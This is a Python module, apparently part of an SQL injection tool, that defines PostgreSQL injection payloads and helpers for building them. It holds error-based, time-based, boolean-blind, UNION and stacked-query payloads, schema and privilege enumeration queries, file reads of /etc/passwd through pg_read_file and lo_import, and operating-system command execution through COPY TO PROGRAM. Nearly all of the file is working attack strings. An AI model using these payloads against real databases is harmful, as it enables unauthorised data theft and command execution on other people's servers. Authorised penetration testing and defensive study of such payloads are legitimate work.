"""PostgreSQL-specific SQL injection payloads."""

from typing import List, Dict


class PostgreSQLPayloads:
    """PostgreSQL-specific SQL injection payloads and techniques."""

    # PostgreSQL error-based payloads
    ERROR_BASED = [
        # CAST error
        "' AND 1=CAST((SELECT version()) AS int)-- -",
        "' AND 1=CAST((SELECT current_user) AS int)-- -",
        "' AND 1=CAST((SELECT current_database()) AS int)-- -",

        # CAST with explicit type
        "' AND CAST((SELECT version()) AS numeric)-- -",

        # XML error extraction
        "' AND 1=CAST((SELECT xmlelement(name sqli,(SELECT version()))) AS text)-- -",

        # Query band error
        "' AND 1=CAST((query_to_xml('SELECT version()',true,true,'')) AS int)-- -",
    ]

    # PostgreSQL time-based payloads
    TIME_BASED = [
        "'; SELECT pg_sleep(5)-- -",
        "' AND (SELECT pg_sleep(5))-- -",
        "' AND pg_sleep(5)-- -",
        "'||pg_sleep(5)-- -",
        "'; SELECT pg_sleep(5);-- -",
        "' AND (SELECT pg_sleep(5))::text=''-- -",
        "' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -",

        # Conditional time-based
        "' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -",
        "' AND (SELECT CASE WHEN (1=2) THEN pg_sleep(0) ELSE pg_sleep(5) END)-- -",
    ]

    # PostgreSQL boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": "' AND CURRENT_DATABASE()=CURRENT_DATABASE()-- -", "false": "' AND CURRENT_DATABASE()='x'-- -"},
        {"true": "' AND 1::int=1-- -", "false": "' AND 1::int=2-- -"},
        {"true": "' AND PG_SLEEP(0)=''-- -", "false": "' AND PG_SLEEP(0)='x'-- -"},
        {"true": "' AND (SELECT 1)=1-- -", "false": "' AND (SELECT 1)=2-- -"},
    ]

    # PostgreSQL information extraction queries
    INFO_QUERIES = {
        'version': "SELECT version()",
        'current_user': "SELECT current_user",
        'session_user': "SELECT session_user",
        'current_database': "SELECT current_database()",
        'current_schema': "SELECT current_schema()",
        'inet_client_addr': "SELECT inet_client_addr()",
        'inet_server_addr': "SELECT inet_server_addr()",
        'pg_backend_pid': "SELECT pg_backend_pid()",
    }

    # PostgreSQL schema enumeration queries
    SCHEMA_QUERIES = {
        'databases': "SELECT datname FROM pg_database",
        'schemas': "SELECT schema_name FROM information_schema.schemata",
        'tables': "SELECT table_name FROM information_schema.tables WHERE table_schema='public'",
        'tables_in_schema': "SELECT table_name FROM information_schema.tables WHERE table_schema='{schema}'",
        'columns': "SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
        'columns_with_type': "SELECT column_name,data_type FROM information_schema.columns WHERE table_name='{table}'",
    }

    # PostgreSQL privilege enumeration
    PRIVILEGE_QUERIES = {
        'is_superuser': "SELECT current_setting('is_superuser')",
        'role_super': "SELECT rolsuper FROM pg_roles WHERE rolname=current_user",
        'role_createdb': "SELECT rolcreatedb FROM pg_roles WHERE rolname=current_user",
        'role_createrole': "SELECT rolcreaterole FROM pg_roles WHERE rolname=current_user",
    }

    # PostgreSQL file operations
    FILE_PAYLOADS = [
        # Read file using pg_read_file (superuser only, PostgreSQL 8.1+)
        "'; SELECT pg_read_file('/etc/passwd')-- -",
        "'; SELECT pg_read_file('/etc/passwd', 0, 1000000)-- -",

        # COPY TO for file read (superuser only)
        "'; COPY (SELECT '') TO '/tmp/test.txt'-- -",

        # Large object operations
        "'; SELECT lo_import('/etc/passwd')-- -",
    ]

    # PostgreSQL command execution
    COMMAND_EXEC = [
        # COPY TO PROGRAM (PostgreSQL 9.3+, superuser only)
        "'; COPY (SELECT '') TO PROGRAM 'id'-- -",
        "'; COPY (SELECT '') TO PROGRAM 'whoami'-- -",
        "'; COPY (SELECT '') TO PROGRAM 'cat /etc/passwd'-- -",
    ]

    # PostgreSQL stacked queries
    STACKED_QUERIES = [
        "'; SELECT pg_sleep(5)-- -",
        "'; SELECT 1-- -",
        "'; CREATE TABLE sqli_test(data text)-- -",
        "'; INSERT INTO sqli_test VALUES('test')-- -",
    ]

    # PostgreSQL string concatenation
    CONCAT_SYNTAX = "{0}||{1}"

    # PostgreSQL comment variations
    COMMENTS = [
        "-- -",
        "--",
        "/**/",
        ";--",
    ]

    # PostgreSQL specific functions for data extraction
    EXTRACTION_FUNCTIONS = {
        'substring': "SUBSTRING(({query}) FROM {pos} FOR {len})",
        'substr': "SUBSTR(({query}),{pos},{len})",
        'left': "LEFT(({query}),{len})",
        'right': "RIGHT(({query}),{len})",
        'ascii': "ASCII(SUBSTRING(({query}) FROM {pos} FOR 1))",
        'length': "LENGTH(({query}))",
        'char_length': "CHAR_LENGTH(({query}))",
    }

    # PostgreSQL type casting
    TYPE_CASTS = {
        'to_int': "({query})::int",
        'to_text': "({query})::text",
        'to_varchar': "({query})::varchar",
        'to_numeric': "({query})::numeric",
    }

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'cast') -> str:
        """Build error-based extraction payload."""
        templates = {
            'cast': f"' AND 1=CAST(({query}) AS int)-- -",
            'xml': f"' AND 1=CAST((SELECT xmlelement(name sqli,({query}))) AS text)-- -",
        }
        return templates.get(technique, templates['cast'])

    @classmethod
    def get_time_payload(cls, condition: str, delay: int = 5) -> str:
        """Build conditional time-based payload."""
        return f"' AND (SELECT CASE WHEN ({condition}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END)-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)}-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_tables_query(cls, schema: str = 'public') -> str:
        """Get query to list tables."""
        return f"SELECT table_name FROM information_schema.tables WHERE table_schema='{schema}'"

    @classmethod
    def get_columns_query(cls, table: str, schema: str = 'public') -> str:
        """Get query to list columns."""
        return f"SELECT column_name FROM information_schema.columns WHERE table_schema='{schema}' AND table_name='{table}'"

    @classmethod
    def get_concat(cls, *args) -> str:
        """Build concatenation expression."""
        return '||'.join(str(arg) for arg in args)

    @classmethod
    def get_string_literal(cls, value: str) -> str:
        """Build string literal with proper escaping."""
        escaped = value.replace("'", "''")
        return f"'{escaped}'"

    @classmethod
    def get_hex_string(cls, value: str) -> str:
        """Convert string to PostgreSQL hex representation."""
        hex_str = value.encode().hex()
        return f"'\\x{hex_str}'"
